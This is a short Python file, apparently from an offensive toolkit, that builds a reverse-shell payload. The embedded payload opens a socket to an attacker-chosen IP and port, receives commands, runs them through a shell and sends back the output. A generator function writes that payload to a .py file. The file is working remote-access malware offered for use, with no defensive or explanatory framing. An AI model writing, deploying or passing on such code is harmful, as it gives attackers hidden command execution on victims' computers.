from colorama import Fore
payload = f"""
import socket, threading, subprocess, os, time

def conn():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        s.connect((f'{ip}', {port}))
    except ConnectionRefusedError:
        time.sleep(5)
        s.connect((f'{ip}', {port}))
    while True:
        data = s.recv(8000)
        data = data.decode()
        if data.startswith('cd'):
            os.chdir(data[3:])
            s.send(f'Changed directory to {{data[3:]}}'.encode())
        else:
            try:
                output = subprocess.run([data], shell=True, capture_output=True, text=True)
            except Exception:
                s.send(f'Error: {{output.stderr}}'.encode())
            s.send(output.stdout.encode())

t = threading.Thread(target=conn, daemon=True)
t.start()
while t.is_alive():
    time.sleep(1)
"""
def generate_payload(payload_name, ip, port):
    with open(f'{payload_name}.py', 'w') as f:
        f.write(payload)

    print(Fore.GREEN + '[*] Payload generated')